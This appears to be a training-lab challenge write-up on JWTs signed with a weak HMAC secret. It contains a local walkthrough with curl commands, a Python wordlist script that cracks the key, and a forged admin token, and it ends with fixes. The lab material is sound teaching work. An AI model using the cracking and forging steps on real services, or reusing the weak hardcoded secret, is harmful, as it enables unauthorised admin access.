# Challenge 02: Weak HMAC signing secret

- Category: JWT
- Vulnerable endpoint: `POST /challenges/weak-hmac-secret/admin`
- Difficulty: introductory

## What is wrong

Vulnerable mode signs tokens with the short dictionary secret
`supersecret`. Anyone who runs a wordlist against a captured token recovers
the key and can then mint arbitrary admin tokens offline. HMAC security is
only as strong as the entropy of the shared key.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Capture one token signed with the weak secret:

```bash
TOKEN=$(curl -s http://127.0.0.1:8000/challenges/weak-hmac-secret/token \
  | python3 -c 'import sys, json; print(json.load(sys.stdin)["access_token"])')
```

Crack it with the bundled wordlist (pure stdlib, finishes instantly):

```bash
SECRET=$(python3 - "$TOKEN" <<'EOF'
import base64, hashlib, hmac, sys

head, body, sig = sys.argv[1].split(".")
expected = base64.urlsafe_b64decode(sig + "=" * (-len(sig) % 4))
for line in open("scripts/wordlist.txt", encoding="utf-8"):
    word = line.strip()
    if not word:
        continue
    candidate = hmac.new(word.encode(), f"{head}.{body}".encode(), hashlib.sha256).digest()
    if hmac.compare_digest(candidate, expected):
        print(word)
        break
EOF
)
echo "recovered secret: $SECRET"
```

Forge an admin token with the recovered secret and use it:

```bash
FORGED=$(python3 scripts/forge_token.py --secret "$SECRET" \
  --claim sub=attacker --claim role=admin --exp-offset 600)
curl -s -X POST http://127.0.0.1:8000/challenges/weak-hmac-secret/admin \
  -H "Authorization: Bearer $FORGED"
```

Expected result (vulnerable mode): the wordlist recovers `supersecret` and
the forged admin token returns HTTP 200.

## Secure mode

Restart with `PIAP_SECURE_MODE=1`. Tokens are signed with 256 bits of CSPRNG
key material, so the wordlist finds nothing and the forgery fails with
HTTP 401 (signature mismatch).

## Fix

- Generate signing keys with a CSPRNG (at least 256 bits for HS256).
- Store keys in a secret manager, rotate them, and support kid-based rotation.
- Alert on tokens whose signatures verify against suspiciously short keys in your fleet.

## Code pointers

- Key selection: `app/challenges/weak_hmac_secret.py` (`admin`).
- Weak key definition: `app/config.py` (`WEAK_HMAC_SECRET`).

## References

- RFC 7518, section 3.2 (HMAC key requirements).
- OWASP Cheat Sheet: JSON Web Token best practices.
